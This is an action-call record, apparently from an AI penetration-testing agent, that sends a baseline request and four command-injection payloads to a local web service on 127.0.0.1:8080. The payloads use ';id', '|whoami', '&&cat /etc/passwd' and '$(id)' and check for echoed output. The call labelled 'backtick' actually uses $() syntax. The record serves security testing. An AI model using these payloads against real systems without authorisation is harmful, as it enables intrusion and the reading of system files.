# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行发送命令注入payload差分测试

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行发送命令注入payload差分测试","identifier":"cmd_injection_batch_test","next_movements":[{"content":"命令注入payload差分测试执行中","id":"cmd_injection_test","op":"doing"}],"server_name":"","tool_compose_payload":"[{\"call_id\":\"baseline\",\"tool_name\":\"do_http_request\",\"call_intent\":\"基线请求 POST / name=test 记录正常响应\",\"params\":{\"url\":\"http://127.0.0.1:8080/\",\"method\":\"POST\",\"post-params\":\"name=test\",\"timeout\":10}},{\"call_id\":\"semicolon\",\"tool_name\":\"do_http_request\",\"call_intent\":\"分号拼接 name=test;id 检查是否回显uid信息\",\"params\":{\"url\":\"http://127.0.0.1:8080/\",\"method\":\"POST\",\"post-params\":\"name=test;id\",\"timeout\":10}},{\"call_id\":\"pipe\",\"tool_name\":\"do_http_request\",\"call_intent\":\"管道符 name=test|whoami 检查是否回显用户名\",\"params\":{\"url\":\"http://127.0.0.1:8080/\",\"method\":\"POST\",\"post-params\":\"name=test|whoami\",\"timeout\":10}},{\"call_id\":\"ampersand\",\"tool_name\":\"do_http_request\",\"call_intent\":\"双与号 name=test\u0026\u0026cat /etc/passwd 检查是否回显passwd内容\",\"params\":{\"url\":\"http://127.0.0.1:8080/\",\"method\":\"POST\",\"post-params\":\"name=test\u0026\u0026cat /etc/passwd\",\"timeout\":10}},{\"call_id\":\"backtick\",\"tool_name\":\"do_http_request\",\"call_intent\":\"反引号 name=test$(id) 检查是否回显命令输出\",\"params\":{\"url\":\"http://127.0.0.1:8080/\",\"method\":\"POST\",\"post-params\":\"name=test$(id)\",\"timeout\":10}}]"}
```

